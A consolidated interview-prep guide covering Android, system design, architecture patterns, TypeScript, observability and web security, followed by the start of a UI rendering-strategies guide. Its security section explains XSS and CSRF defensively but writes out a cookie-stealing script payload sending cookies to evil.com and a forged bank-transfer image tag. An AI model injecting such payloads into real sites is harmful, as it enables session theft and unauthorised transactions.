**Q5: What is the ViewHolder pattern in RecyclerView and why is it important?**

**Answer:**
RecyclerView displays potentially thousands of items, but only ~10-20 are visible at once. The ViewHolder pattern eliminates repeated calls to `findViewById()` — one of the most expensive operations in Android (traverses the view tree).

```mermaid
flowchart LR
    WITHOUT["Without ViewHolder\nFor EVERY bind:\nfindViewById(R.id.title) // expensive tree walk\nfindViewById(R.id.subtitle) // expensive tree walk\nfindViewById(R.id.image) // expensive tree walk\n× 1000 items = 3000 tree traversals"] --> SLOW["Lag / jank\n< 60fps scrolling"]

    WITH["With ViewHolder\nonCreate: find views ONCE, store refs\nonBind: just use stored refs\nholder.titleView.text = item.title\nholder.imageView.setImageResource(item.icon)\nReuse ViewHolder as item scrolls off-screen"] --> FAST["60fps smooth scrolling"]

    style WITHOUT fill:#ef4444,color:#fff
    style WITH fill:#22c55e,color:#fff
    style SLOW fill:#ef4444,color:#fff
    style FAST fill:#22c55e,color:#fff
```

---

**Q6: What are the differences between `Activity`, `Fragment`, and `ViewModel` in Android?**

| | Activity | Fragment | ViewModel |
|---|---|---|---|
| **What is it** | A single focused user action; entry point for UI | Reusable UI component; nested inside Activity | Stores and manages UI-related data |
| **Owns** | UI lifecycle, window | Portion of UI within Activity | Data that should survive config changes |
| **Survives rotation** | No — recreated on rotation | No — recreated (unless retain state) | **Yes** — survives orientation change |
| **Has UI** | Yes | Yes | No — no UI; holds data and logic |
| **Use case** | Each screen or major entry point | Reusable UI sections (tabs, dialogs, lists) | Fetch/cache data; expose to Fragment/Activity |
| **Lifecycle** | `onCreate` → `onStart` → `onResume` → `onPause` → `onStop` → `onDestroy` | Mirrors Activity lifecycle + `onAttach`/`onDetach` | Created on first access; cleared on Activity/Fragment finish |

---

## 2. System Design HLD Q&A

### Data Centers & Servers

```mermaid
flowchart TD
    USER["User Request"] --> DNS["DNS Resolution\n(Domain → IP)"] --> LB["Load Balancer\n(Distributes traffic)"]
    LB --> WEB["Web Tier\n(Stateless servers)\nHorizontally scalable"]
    WEB --> CACHE["Cache Tier\n(Redis / Memcached)\nFast in-memory data"]
    WEB --> APP["Application Tier\n(Business Logic)"]
    APP --> CACHE
    APP --> DB_PRIMARY["Primary DB\n(Writes)"]
    DB_PRIMARY -->|"Replication"| DB_REPLICA["Replica DBs\n(Reads — scale horizontally)"]
    APP --> QUEUE["Message Queue\n(Async tasks)"]
    QUEUE --> WORKERS["Background Workers\n(Email, image resize, notifications)"]
    WEB --> CDN["CDN\n(Static assets)"]

    style LB fill:#0078D4,color:#fff
    style CACHE fill:#22c55e,color:#fff
    style CDN fill:#8b5cf6,color:#fff
    style QUEUE fill:#f59e0b,color:#fff
```

**Q7: Explain vertical scaling vs horizontal scaling.**

| | Vertical Scaling (Scale Up) | Horizontal Scaling (Scale Out) |
|---|---|---|
| **What** | Upgrade to bigger server (more CPU, RAM) | Add more servers |
| **Limit** | Physical hardware ceiling | Virtually unlimited |
| **Downtime** | Usually requires downtime | No downtime (rolling deploy) |
| **Cost** | Expensive at large scale | Commodity hardware |
| **Failure** | Single point of failure | Redundant — one server down = others serve |
| **Statefulness** | Easy — one box holds state | Hard — must externalize state (Redis, DB) |
| **Best for** | Databases (until sharding needed) | Web servers, API servers, workers |

---

**Q8: What is database sharding and when is it needed?**

**Answer:**
Sharding is horizontal partitioning of a database — distributing data across multiple database servers (shards), each holding a subset of the total data.

```mermaid
flowchart LR
    APP["Application"] -->|"userId % 3 = 0"| SHARD0["Shard 0\nUsers 0, 3, 6, 9..."]
    APP -->|"userId % 3 = 1"| SHARD1["Shard 1\nUsers 1, 4, 7, 10..."]
    APP -->|"userId % 3 = 2"| SHARD2["Shard 2\nUsers 2, 5, 8, 11..."]

    style APP fill:#0f172a,color:#fff
    style SHARD0 fill:#0078D4,color:#fff
    style SHARD1 fill:#22c55e,color:#fff
    style SHARD2 fill:#8b5cf6,color:#fff
```

**Sharding strategies:**
- **Range-based**: users A-M on shard 1; N-Z on shard 2. Simple but may create "hot" shards.
- **Hash-based**: `hash(userId) % N`. Uniform distribution; hard to re-shard.
- **Directory-based**: Lookup table maps key → shard. Flexible; lookup table is a bottleneck.

**Challenges:** Cross-shard joins are complex; shard key must be chosen wisely; rebalancing shards requires data migration.

---

**Q9: What is the N+1 query problem and how is it resolved?**

**Answer:**
N+1 occurs when fetching a list of N items, then making one additional query per item to fetch related data — totaling N+1 queries.

Example: Fetch 100 posts (1 query), then for each post fetch its author (100 queries) = 101 queries instead of 2.

**Solutions:**
1. **Eager loading** (JOINs or DataLoader) — fetch posts and authors in 2 queries; join in application
2. **GraphQL DataLoader** — batches all author requests into one query per request cycle
3. **ORM include/join**: `db.posts.findMany({ include: { author: true } })` — generates efficient JOIN

---

**Q10: What is eventual consistency and when is it acceptable?**

**Answer:**
In distributed systems, **strong consistency** guarantees all nodes see the same data simultaneously after a write. **Eventual consistency** allows nodes to temporarily diverge — they will converge to the same state *eventually* (in seconds/milliseconds after replication).

**Eventual consistency is acceptable when:**
- Social feeds (seeing a post 1 second late is fine)
- Product reviews (review appearing after 5 seconds is acceptable)
- Profile updates (avatar change propagating with small delay is fine)

**Strong consistency is required when:**
- Bank account balance (you should never see a stale balance after a transfer)
- Inventory reservation (two users can't buy the last item simultaneously)
- Authentication token validation (must be valid/revoked in real-time)

---

**Q11: What is an ElasticSearch / ELK stack and when would you use it?**

```mermaid
flowchart LR
    SOURCES["Application Logs\nMetrics\nEvents"] --> LOGSTASH["Logstash\n(Ingest + transform pipeline)\nFilter, parse, enrich"]
    SOURCES --> BEATS["Filebeat / Metricbeat\n(Lightweight shippers\nrun on each server)"]
    LOGSTASH --> ES["Elasticsearch\n(Distributed full-text search engine)\nJSON documents\nInverted index\nNear-real-time search"]
    BEATS --> ES
    ES --> KIBANA["Kibana\n(Visualization layer)\nDashboards, log search,\nalerts, anomaly detection"]

    style LOGSTASH fill:#f59e0b,color:#fff
    style ES fill:#22c55e,color:#fff
    style KIBANA fill:#0078D4,color:#fff
```

**When to use ElasticSearch:**
- Full-text search with relevance scoring (not possible with SQL LIKE)
- Log aggregation and analysis (ELK/EFK stack)
- Autocomplete / typeahead with fuzzy matching
- Analytics over large datasets in near-real-time

**When NOT to use ElasticSearch:**
- Primary database (no ACID transactions, no referential integrity)
- Simple CRUD — SQL is simpler
- Very small datasets — overhead not worth it

---

## 3. Frontend Architecture Patterns

**Q12: What is the key difference between MVVM and MVI?**

```mermaid
flowchart LR
    subgraph MVVM ["MVVM — Two-Way Binding"]
        V1["View"] <-->|"Observes / binds\n(can be complex)"| VM1["ViewModel"]
        VM1 <--> M1["Model"]
    end

    subgraph MVI ["MVI — Unidirectional Data Flow"]
        V2["View\n(renders State,\ndispatches Intents)"] -->|"User Intents\n(Click, Scroll, Type)"| M2["Model\n(State + Reducer)\nReducer: (State, Intent) → NewState"]
        M2 -->|"New State\n(immutable, single source of truth)"| V2
    end

    style VM1 fill:#0078D4,color:#fff
    style M2 fill:#22c55e,color:#fff
```

**Key difference:** MVVM allows ViewModel to modify View's state in multiple places (imperative updates). MVI enforces that all state changes go through a single Reducer function — making state transitions predictable and testable. MVI is essentially Redux for mobile.

---

**Q13: How does Clean Architecture enforce the Dependency Rule?**

**Answer:**

```mermaid
flowchart TD
    subgraph LAYERS ["Clean Architecture Layers (outer → inner)"]
        FRAMEWORK["Frameworks & Drivers\n(React, Express, SQLite, REST)"] 
        ADAPTER["Interface Adapters\n(Controllers, Presenters, ViewModels, Repositories Impl)"]
        USECASE["Application Business Rules\n(Use Cases / Interactors)"]
        ENTITY["Enterprise Business Rules\n(Entities — core domain models)"]
    end

    FRAMEWORK -->|"depends on"| ADAPTER -->|"depends on"| USECASE -->|"depends on"| ENTITY

    RULE["Dependency Rule:\nSource code can only point inward\nENTITY has ZERO imports from outer layers\nCan swap React for Vue without touching Use Cases"]

    style ENTITY fill:#22c55e,color:#fff
    style USECASE fill:#0078D4,color:#fff
    style ADAPTER fill:#8b5cf6,color:#fff
    style FRAMEWORK fill:#f59e0b,color:#fff
    style RULE fill:#ef4444,color:#fff
```

**In practice:** A `PlaceOrderUseCase` class imports only `OrderRepository` interface (defined in the same inner ring). The actual `SQLiteOrderRepository` implementation (outer ring) depends on that interface — not vice versa. You can swap SQLite for PostgreSQL without touching `PlaceOrderUseCase`.

---

**Q14: What is the Facade pattern and how is it used in frontend?**

**Answer:**
Facade provides a simplified interface to a complex subsystem. The caller doesn't need to know about all the moving parts inside.

**Frontend example:**
```typescript
// WITHOUT FACADE: caller must know internals
const response = await fetch('/api/users', {
  method: 'GET',
  headers: { 'Authorization': `Bearer ${getToken()}`, 'Content-Type': 'application/json' },
  signal: AbortSignal.timeout(5000)
})
if (!response.ok) { /* retry logic ... */ }
const data = await response.json()

// WITH FACADE: simple interface hiding complexity
const data = await apiClient.get<User[]>('/users')
// apiClient.get() internally handles: auth headers, retry, timeout, error handling, JSON parsing
```

The `apiClient` Facade hides `fetch`, token refresh, retry logic, error normalization — callers just call `.get()` / `.post()`.

---

## 4. TypeScript Advanced Q&A

**Q15: What is the difference between `unknown` and `any` in TypeScript?**

| | `any` | `unknown` |
|---|---|---|
| **Assignment** | Assignable to/from anything | Can receive any value, but can't be assigned without narrowing |
| **Operations** | No type checking — you can call any method | Must narrow type before use |
| **Safety** | Opt out of type system — unsafe | Safe — forces you to check the type first |
| **When to use** | Legacy JS migration, truly dynamic values (escape hatch) | API responses, user input — you get *something* but must handle all types |

```typescript
// any — unsafe, no errors (type checking disabled)
let x: any = "hello"
x.toFixed(2) // TypeScript is fine with this — runtime error!

// unknown — safe, must narrow before use
let y: unknown = "hello"
if (typeof y === "string") {
  y.toUpperCase() // OK — narrowed to string
}
y.toUpperCase() // Error: Object is of type 'unknown'
```

---

**Q16: What are TypeScript Generics and why are they useful?**

**Answer:**
Generics allow writing type-safe code that works with multiple types without losing type information.

```typescript
// Without generics — loses type info
function getFirst(arr: any[]): any {
  return arr[0]
}
const name = getFirst(["Alice", "Bob"]) // name is 'any' — no autocomplete, no safety

// With generics — type flows through
function getFirst<T>(arr: T[]): T {
  return arr[0]
}
const name = getFirst(["Alice", "Bob"]) // name is 'string' — type inference works!
const num = getFirst([1, 2, 3])         // num is 'number'

// Real-world: typed API response
async function fetchData<T>(url: string): Promise<T> {
  const response = await fetch(url)
  return response.json() as T
}
const users = await fetchData<User[]>('/api/users') // users is User[]
```

---

**Q17: What are TypeScript Decorators and where are they used?**

**Answer:**
Decorators are a stage-3 TC39 proposal (stable in TypeScript 5+) and experimental feature for adding metadata or transforming classes, methods, properties, or parameters.

```typescript
// Class decorator — adds logging to all method calls
function WithLogging(constructor: Function) {
  console.log(`Class ${constructor.name} instantiated`)
}

@WithLogging
class UserService {
  getUser(id: string) { /* ... */ }
}

// Method decorator — measures execution time
function Trace(target: any, key: string, descriptor: PropertyDescriptor) {
  const original = descriptor.value
  descriptor.value = async function(...args: any[]) {
    const start = Date.now()
    const result = await original.apply(this, args)
    console.log(`${key} took ${Date.now() - start}ms`)
    return result
  }
}
```

**Common usage:** NestJS (`@Controller`, `@Get`, `@Injectable`), Angular (`@Component`, `@Input`), TypeORM (`@Entity`, `@Column`), class-validator (`@IsEmail`, `@MinLength`).

---

**Q18: What is the difference between `interface` and `type` for defining function signatures?**

```typescript
// Both can define function types
interface Formatter {
  (value: string): string
}

type Formatter = (value: string) => string

// IMPORTANT DIFFERENCE: interface can be extended/merged
interface Animal {
  name: string
}
interface Animal {  // Declaration merging — adds to same interface
  age: number
}
// Animal now has both name and age

// type cannot be redeclared
type Animal = { name: string }
type Animal = { age: number } // Error: Duplicate identifier 'Animal'
```

**Rule of thumb:** Use `interface` for object shapes that may be extended (especially in library code). Use `type` for unions, intersections, computed types, and function types.

---

**Q19: What are TypeScript `keyof` and `typeof` operators?**

```typescript
// keyof — produces a union of all keys of a type
interface User {
  id: number
  name: string
  email: string
}
type UserKeys = keyof User // "id" | "name" | "email"

function getProperty<T, K extends keyof T>(obj: T, key: K): T[K] {
  return obj[key]
}
getProperty(user, "name")  // TypeScript knows return type is string
getProperty(user, "age")   // Error: "age" is not a key of User

// typeof — gets the type of a value (inferred from runtime value)
const defaultConfig = { theme: "dark", lang: "en", fontSize: 14 }
type Config = typeof defaultConfig
// Config is: { theme: string; lang: string; fontSize: number }
```

---

## 5. BFF Pattern Deep-Dive

```mermaid
flowchart TD
    subgraph PROBLEM ["Problem: One API for All Clients"]
        GENERIC_API["Generic Backend API\n- Returns ALL fields (over-fetch for mobile)\n- Cannot handle different auth schemes\n- Aggregation logic pushed to each frontend client\n- Mobile and web get same payload shape"]
    end

    subgraph SOLUTION ["Solution: Backend for Frontend"]
        WEB_CLIENT2["Web Client\n(React, Next.js)"] --> WEB_BFF2["Web BFF\n(Node.js / Next.js API Routes)\n- Aggregates: user + orders + recommendations\n- Returns rich payload optimized for large screen\n- Server-side session handling\n- Can render server components"]

        MOB_CLIENT2["Mobile Client\n(iOS / Android)"] --> MOB_BFF2["Mobile BFF\n(.NET Minimal API / Express)\n- Lightweight: only essential fields\n- JWT-based auth optimized for native apps\n- Push notification token registration\n- Handles poor connectivity edge cases"]

        WEB_BFF2 --> BACKEND["Downstream Microservices\n(User Service, Order Service,\nProduct Service, Recommendation Engine)"]
        MOB_BFF2 --> BACKEND
    end

    style GENERIC_API fill:#ef4444,color:#fff
    style WEB_BFF2 fill:#0078D4,color:#fff
    style MOB_BFF2 fill:#22c55e,color:#fff
    style BACKEND fill:#0f172a,color:#fff
```

**Q20: What are the main responsibilities of a BFF?**

| Responsibility | Example |
|---|---|
| **Request aggregation** | Merge `/users/{id}` + `/orders?userId={id}` + `/recommendations/{userId}` into one response |
| **Response transformation** | Convert ISO date strings to user's local timezone; format prices to locale currency |
| **Authentication** | Handle OAuth token exchange; manage session cookies; inject auth headers to downstream calls |
| **Protocol translation** | Accept REST from client → call gRPC downstream services |
| **Client-specific optimization** | Mobile BFF compresses images; web BFF includes additional metadata for SEO |
| **Error handling** | Translate downstream errors to client-friendly messages; implement retry for downstream |
| **Rate limiting** | Protect downstream services from frontend load spikes |

---

## 6. RADIO Framework Worked Example

### Design: "Twitter/X-like News Feed"

```mermaid
flowchart LR
    R["R — Requirements\nFunctional:\n• View personalized feed (posts from followed users)\n• Infinite scroll\n• Like/Retweet/Comment\n• Real-time new post notifications\n\nNon-Functional:\n• < 2s initial load\n• 100M DAU\n• 99.9% availability\n• Offline: show last 50 cached posts"] --> A

    A["A — Architecture\n• Next.js SSG for initial shell\n• Client-side infinite scroll\n• WebSocket connection for real-time updates\n• BFF aggregates user service + post service + media service\n• CDN for images + static assets\n• Redis for feed cache"] --> D

    D["D — Data Model & API\nPost: { id, authorId, content, mediaUrls[], likes, createdAt }\nGET /feed?cursor=<timestamp>&limit=20 (cursor pagination)\nWS /realtime — push new post notifications\nPOST /posts/{id}/like — optimistic UI"] --> I

    I["I — Interface & Optimizations\n• IntersectionObserver for infinite scroll trigger\n• React Query with stale-while-revalidate for feed cache\n• Images: lazy-loaded, srcset for DPR, WebP format\n• Service Worker caches last 50 posts offline\n• Debounce search input 300ms\n• Critical CSS inline, rest async"] --> O

    O["O — Observability\n• Sentry for JS errors + performance\n• LCP target < 2.5s, CLS < 0.1\n• Feature flag: disable WebSockets fallback to SSE\n• A/B test: chronological vs algorithmic feed\n• Synthetic monitoring on key user journeys"]

    style R fill:#0078D4,color:#fff
    style A fill:#8b5cf6,color:#fff
    style D fill:#22c55e,color:#fff
    style I fill:#f59e0b,color:#fff
    style O fill:#ef4444,color:#fff
```

---

## 7. SOLID Principles Q&A

**Q21: Give a real frontend/mobile example of violating and fixing the Single Responsibility Principle.**

**Violation:**
```typescript
// GOD COMPONENT — does everything
const ProductPage = () => {
  const [products, setProducts] = useState([])
  const [loading, setLoading] = useState(false)
  const [user, setUser] = useState(null)

  useEffect(() => {
    fetch('/api/products').then(r => r.json()).then(setProducts)  // fetching
    fetch('/api/user').then(r => r.json()).then(setUser)           // fetching
  }, [])

  const formatPrice = (p) => `$${(p / 100).toFixed(2)}`           // formatting
  const validateAuth = () => user?.role === 'admin'                // auth logic
  const trackView = () => analytics.track('product_view')         // analytics

  return ( /* rendering */ )
}
```

**Fix:**
```typescript
// Separate responsibilities
const useProducts = () => { /* fetching only */ }
const useAuth = () => { /* auth only */ }
const formatPrice = (cents: number) => `$${(cents / 100).toFixed(2)}` // utility
const ProductCard = ({ product }) => { /* rendering only */ }
const ProductPage = () => { /* orchestrates, renders */ }
```

---

**Q22: What does the Open/Closed Principle look like in a TypeScript UI pattern?**

**Violation:** Adding a new chart type requires modifying existing code:
```typescript
function renderChart(type: string, data: any[]) {
  if (type === 'bar') { renderBarChart(data) }
  else if (type === 'line') { renderLineChart(data) }
  else if (type === 'pie') { /* add more if/else to ADD a new type */ }
}
```

**Fix:** Open for extension (add new type), closed for modification:
```typescript
interface Chart {
  render(data: any[]): JSX.Element
}

class BarChart implements Chart {
  render(data: any[]) { return <BarChartComponent data={data} /> }
}
class LineChart implements Chart {
  render(data: any[]) { return <LineChartComponent data={data} /> }
}
// To add PieChart: new class PieChart implements Chart — no existing code changes
class ChartFactory {
  static create(type: string): Chart { /* map type to class */ }
}
```

---

**Q23: Explain the Dependency Inversion Principle in an iOS/Android context.**

```mermaid
flowchart LR
    subgraph WRONG ["Wrong — Tight Coupling"]
        VC["ViewController / Activity"] -->|"Directly imports and creates"| COREDATA["CoreData / Room\n(Specific implementation)"]
    end

    subgraph RIGHT ["Right — Dependency Inversion"]
        VC2["ViewController / Activity"] -->|"Depends on abstraction"| REPO["FeedRepository\n(Protocol / Interface)"]
        REPO -->|"Concrete implementation injected"| CD_IMPL["CoreDataFeedRepository"]
        REPO -->|"Test implementation injected"| MOCK_REPO["MockFeedRepository\n(returns test data in-memory)"]
    end

    style COREDATA fill:#ef4444,color:#fff
    style REPO fill:#22c55e,color:#fff
    style MOCK_REPO fill:#0078D4,color:#fff
```

High-level modules (ViewController, ViewModel) define what they need via abstractions (protocols/interfaces). Low-level modules (CoreData, Room, network layer) implement those abstractions. The DI container wires them together at runtime.

---

## 8. Design Patterns Q&A

**Q24: What is the Observer pattern and how is it used in modern frameworks?**

**Answer:**
Observer defines a one-to-many relationship: when the Subject (Observable) state changes, all registered Observers are notified automatically.

```mermaid
flowchart LR
    SUBJECT["Subject / Observable\n(holds state)\n+ subscribe(Observer)\n+ unsubscribe(Observer)\n+ notify() — calls all observers"] -->|"Notifies on change"| O1["Observer 1\n(UI Component A)"]
    SUBJECT -->|"Notifies on change"| O2["Observer 2\n(UI Component B)"]
    SUBJECT -->|"Notifies on change"| O3["Observer 3\n(Analytics Tracker)"]

    style SUBJECT fill:#0f172a,color:#fff
    style O1 fill:#22c55e,color:#fff
    style O2 fill:#22c55e,color:#fff
    style O3 fill:#8b5cf6,color:#fff
```

**Framework implementations:**
- React: `useState` (Zustand store) + component re-renders on state change
- SwiftUI: `@ObservableObject` + `@Published` properties
- Android: `LiveData.observe(lifecycleOwner, observer)`
- RxJS: `Observable.subscribe(observer)`
- DOM: `addEventListener('click', handler)`

---

**Q25: What is the Strategy pattern and when should you use it on the frontend?**

**Answer:**
Strategy defines a family of algorithms, encapsulates each one, and makes them interchangeable. The client selects the strategy at runtime.

```typescript
// Strategy interface
interface SortStrategy<T> {
  sort(items: T[]): T[]
}

// Concrete strategies
class PriceAscending implements SortStrategy<Product> {
  sort(items: Product[]) { return [...items].sort((a, b) => a.price - b.price) }
}
class RatingDescending implements SortStrategy<Product> {
  sort(items: Product[]) { return [...items].sort((a, b) => b.rating - a.rating) }
}
class Newest implements SortStrategy<Product> {
  sort(items: Product[]) { return [...items].sort((a, b) => b.createdAt - a.createdAt) }
}

// Context: user selects sort strategy
const productList = new ProductList(new PriceAscending()) // inject at runtime
productList.setStrategy(new RatingDescending()) // swap strategy without changing ProductList
```

---

**Q26: What is the Singleton pattern, when is it useful, and when is it an anti-pattern?**

**Answer:**

| | Appropriate Singleton | Anti-pattern Singleton |
|---|---|---|
| **Example** | Logger, Analytics, EventBus | NetworkManager, DataRepository |
| **Why OK** | True single instance needed (one logger per app) | Creates hidden global state — hard to test |
| **Why problematic for the bad example** | NetworkManager as singleton makes unit testing impossible (can't inject mock) | — |
| **Solution for anti-pattern** | Use DI container — inject `NetworkService` protocol, not a concrete singleton | — |

---

## 9. Observability & Monitoring

### Monitoring Stack

```mermaid
flowchart TD
    SOURCES2["Data Sources"] --> LOGS["Application Logs\n(Winston, Pino, console.log\nStructured: JSON format\nLogLevel: debug/info/warn/error)"]
    SOURCES2 --> METRICS["Metrics\n(Prometheus, StatsD, Datadog agent)\nCounters, Gauges, Histograms\nRequest rate, error rate, latency p95/p99"]
    SOURCES2 --> TRACES["Distributed Traces\n(OpenTelemetry, Jaeger, Zipkin)\nEnd-to-end request tracing\nIdentify slow dependencies"]

    LOGS --> AGGREGATOR["Log Aggregator\n(ELK / Datadog / Splunk / Grafana Loki)"]
    METRICS --> DASHBOARD["Dashboards\n(Grafana, Datadog, CloudWatch)"]
    TRACES --> TRACE_UI["Trace Explorer\n(Jaeger, Zipkin, Datadog APM)"]

    DASHBOARD --> ALERT["Alerting\nPagerDuty / OpsGenie\nAlert on: error rate spike,\nlatency > SLO, crash rate increase"]

    style LOGS fill:#0078D4,color:#fff
    style METRICS fill:#22c55e,color:#fff
    style TRACES fill:#8b5cf6,color:#fff
    style ALERT fill:#ef4444,color:#fff
```

**Q27: What is the difference between logging, metrics, and traces?**

| | Logs | Metrics | Traces |
|---|---|---|---|
| **What** | Timestamped events with context | Numeric measurements over time | End-to-end path of a single request |
| **Format** | Text / JSON records | Number + labels (Prometheus format) | Spans with parent/child relationships |
| **Best for** | Debugging specific errors; audit trails | Alerting; dashboards; SLOs | Performance bottleneck identification; dependency mapping |
| **Cardinality** | High (every event) | Low-Medium (label combos) | High (one trace per request) |
| **Storage cost** | High | Low | Medium |

---

**Q28: What is an SLO (Service Level Objective)?**

**Answer:**
An SLO is a target measurement for a service's reliability:
- **SLA** (Service Level Agreement) — contractual commitment to customers
- **SLO** (Service Level Objective) — internal target that's stricter than SLA
- **SLI** (Service Level Indicator) — the actual measured metric

Example:
- SLA: 99.9% uptime (8.7 hours downtime/year permitted — if breached, refund customers)
- SLO: 99.95% uptime (target to stay well within SLA)
- SLI: `successful_requests / total_requests` measured over 30 days

**Error Budget:** Time (or request percentage) you can afford to be below SLO before breaching SLA. If SLO = 99.95%, error budget = 0.05% = ~26 minutes/month. Burn through the error budget = no more risky deployments until next month.

---

## 10. Security Q&A

**Q29: What is XSS (Cross-Site Scripting) and how do you prevent it?**

```mermaid
flowchart LR
    ATTACK["Attacker\nInjects: <script>document.location='evil.com?c='+document.cookie</script>\nin a comment, review, or form field"] -->|"Stored in DB"| SERVER["Server\nStores unsanitized content\nServes it to other users in HTML"]
    SERVER --> VICTIM["Victim's Browser\nExecutes injected script\nCookies/session stolen"]

    PREVENT["Prevention:\n1. React/Angular auto-escapes JSX output\n2. Never use innerHTML or dangerouslySetInnerHTML with user input\n3. DOMPurify.sanitize() for rich text\n4. Content-Security-Policy header restricts script sources\n5. HttpOnly cookies (can't be read by JS even if XSS occurs)"]

    style ATTACK fill:#ef4444,color:#fff
    style VICTIM fill:#ef4444,color:#fff
    style PREVENT fill:#22c55e,color:#fff
```

---

**Q30: What is CSRF (Cross-Site Request Forgery) and how is it prevented?**

**Answer:**
CSRF tricks a logged-in user's browser into making an unintended request to your server (because the browser automatically sends cookies).

**Example attack:**
1. User is logged into bank.com (session cookie is active)
2. User visits evil.com — malicious page has `<img src="https://bank.com/transfer?amount=10000&to=hacker">` 
3. Browser fetches that URL with the user's bank.com cookies — transfer executed!

**Prevention:**
- **`SameSite=Strict` or `SameSite=Lax` cookies** — browser won't send cookies on cross-site requests
- **CSRF Token** — hidden form field with a random token; server validates it matches the session token
- **Double Submit Cookie** — JS reads a non-HttpOnly cookie and submits it as a header; cross-site JS can't read cookies

**Modern standard:** `SameSite=Lax` cookies (default in modern browsers) + CSRF token for sensitive mutations (bank transfers, password change).

---

## Source Attribution

| Section | Primary Source | Additional Sources |
|---|---|---|
| UI interview questions core | Description-UI-Questions-Clean.md | Description-UI-Architecture-Complete.md, Description-Questions-Complete.md, Description-Questions2-Complete.md |
| Rendering strategies, module federation, CQRS, headless | Description-UI-Architecture-Complete.md | — |
| CSS/WCAG/ARIA, PWA, critical rendering path | Description-Questions-Complete.md | — |
| Android deep-dive, RADIO framework, design-patterns Q&A | Description-Questions2-Complete.md | — |

*Consolidated: July 2026 | DocDedupAnalyzer Agent v1.0*
*Original files: Description-UI-Questions-Clean.md, Description-UI-Architecture-Complete.md, Description-Questions-Complete.md, Description-Questions2-Complete.md | Zero data loss guaranteed*


---

<a id="document-003"></a>
## Source: `consolidated_md\Description-UI-Design-Architecture-Complete.md`

> Source content follows verbatim. The archived source is the canonical copy.

# UI Design & Architecture — Complete Guide (TypeScript / React)

---

## Table of Contents

1. [Web Rendering Strategies](#1-web-rendering-strategies)
2. [Micro Frontend Architecture](#2-micro-frontend-architecture)
3. [Rendering Performance Optimization](#3-rendering-performance-optimization)
4. [Lazy Loading & Bundle Optimization](#4-lazy-loading--bundle-optimization)
5. [API Optimization & Client-Side Caching](#5-api-optimization--client-side-caching)
6. [Rate Limiting: Debounce & Throttle](#6-rate-limiting-debounce--throttle)
7. [Pagination: Offset vs Cursor](#7-pagination-offset-vs-cursor)
8. [Communication Protocols](#8-communication-protocols)
9. [Availability, Accessibility & Consistency](#9-availability-accessibility--consistency)
10. [Browser Storage: Cookies vs LocalStorage vs SessionStorage](#10-browser-storage-cookies-vs-localstorage-vs-sessionstorage)
11. [Front-end Application Optimizations](#11-front-end-application-optimizations)
12. [Image Asset Optimization](#12-image-asset-optimization)
13. [Code Quality Management](#13-code-quality-management)
14. [XSS Attacks & Prevention](#14-xss-attacks--prevention)
15. [Content Delivery Networks](#15-content-delivery-networks)
16. [Critical CSS](#16-critical-css)
17. [Accessibility: ARIA & Semantic HTML](#17-accessibility-aria--semantic-html)
18. [Script Loading: defer vs async](#18-script-loading-defer-vs-async)
19. [ES6 Imports: Static vs Dynamic](#19-es6-imports-static-vs-dynamic)
20. [Core Web Vitals: CLS](#20-core-web-vitals-cls)
21. [Essential vs Derived State](#21-essential-vs-derived-state)
22. [TypeScript Advanced Concepts](#22-typescript-advanced-concepts)
23. [Backend for Frontend Pattern](#23-backend-for-frontend-pattern)
24. [RADIO Framework for System Design](#24-radio-framework-for-system-design)
25. [Front-end Architecture Patterns](#25-front-end-architecture-patterns)
26. [Thick vs Thin Clients](#26-thick-vs-thin-clients)
27. [Software Design Patterns](#27-software-design-patterns)
28. [Cross-Cutting Themes](#cross-cutting-themes)

---

## 1. Web Rendering Strategies

### Overview
Modern web applications choose between five rendering strategies based on content dynamism, performance requirements, and SEO needs. Each strategy defines when HTML is generated — at build time, on each request, or in the browser — directly impacting Time to First Byte (TTFB), SEO, and user experience.

### Architecture Diagram

```mermaid
flowchart TD
    subgraph Build["Build Time"]
        SSG["SSG\nStatic Site Generation\nFastest load"]
        ISR["ISR\nIncremental Static\nRegeneration"]
    end
    subgraph Request["Per Request"]
        SSR["SSR\nServer Side Rendering\nDynamic content"]
        PPR["PPR\nPartial Pre-Rendering\nHybrid"]
    end
    subgraph Client["Client Side"]
        CSR["CSR\nClient Side Rendering\nBlank HTML first"]
    end

    SSG -->|"Fastest TTFB\nBest SEO"| OUT1["Static Asset\nServed from CDN"]
    ISR -->|"Revalidates on demand"| OUT2["Updated Static Page"]
    SSR -->|"Fresh HTML per request"| OUT3["Dynamic HTML from Server"]
    CSR -->|"JS bundle loads then fetches"| OUT4["Interactive SPA"]
    PPR -->|"Pre-render shell + dynamic slots"| OUT5["Hybrid Output"]

    classDef buildnode fill:#22c55e,color:#fff
    classDef reqnode fill:#8b5cf6,color:#fff
    classDef clientnode fill:#f59e0b,color:#fff
    classDef out fill:#1e40af,color:#fff
    class SSG,ISR buildnode
    class SSR,PPR reqnode
    class CSR clientnode
    class OUT1,OUT2,OUT3,OUT4,OUT5 out
```

### Strategy Comparison

| Strategy | When HTML is Generated | Best For | SEO | TTFB |
|---|---|---|---|---|
| SSG | Build time | Blogs, docs, marketing | Excellent | Fastest |
| ISR | Build + on-demand revalidation | E-commerce listings | Good | Fast |
| SSR | Each request | News, dashboards, auth pages | Good | Medium |
| CSR | In the browser | Admin panels, SPAs | Poor | Slow initial |
| PPR | Partial build + partial request | Social feeds, mixed pages | Good | Fast shell |

### Next.js Implementation

```typescript
// SSG — generateStaticParams (app dir)
export async function generateStaticParams() {
  const products = await fetchAllProducts();
  return products.map(p => ({ id: p.id }));
}

// ISR — revalidate at route segment level
export const revalidate = 60; // seconds

export default async function ProductPage({ params }: { params: { id: string } }) {
  const product = await fetchProduct(params.id);
  return <ProductView product={product} />;
}

// SSR — dynamic (no cache)
export const dynamic = 'force-dynamic';

export default async function DashboardPage() {
  const data = await fetchLiveMetrics(); // runs on every request
  return <Dashboard data={data} />;
}

// CSR — client component with useEffect
'use client';
export default function ChatPage() {
  const [messages, setMessages] = React.useState([]);
  React.useEffect(() => {
    fetchMessages().then(setMessages);
  }, []);
  return <Chat messages={messages} />;
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| When would you choose SSG over SSR? | SSG when content changes infrequently (blogs, docs) — served from CDN with zero server compute. SSR when content is user-specific or changes every request. |
| What is ISR? | ISR lets you update statically generated pages without a full rebuild. Set `revalidate` seconds; Next.js regenerates the page in the background after a request post-expiry. |
| What is PPR? | Partial Pre-Rendering mixes a pre-rendered static shell with dynamic streaming slots. The shell loads instantly from CDN; async components stream in dynamic data. |
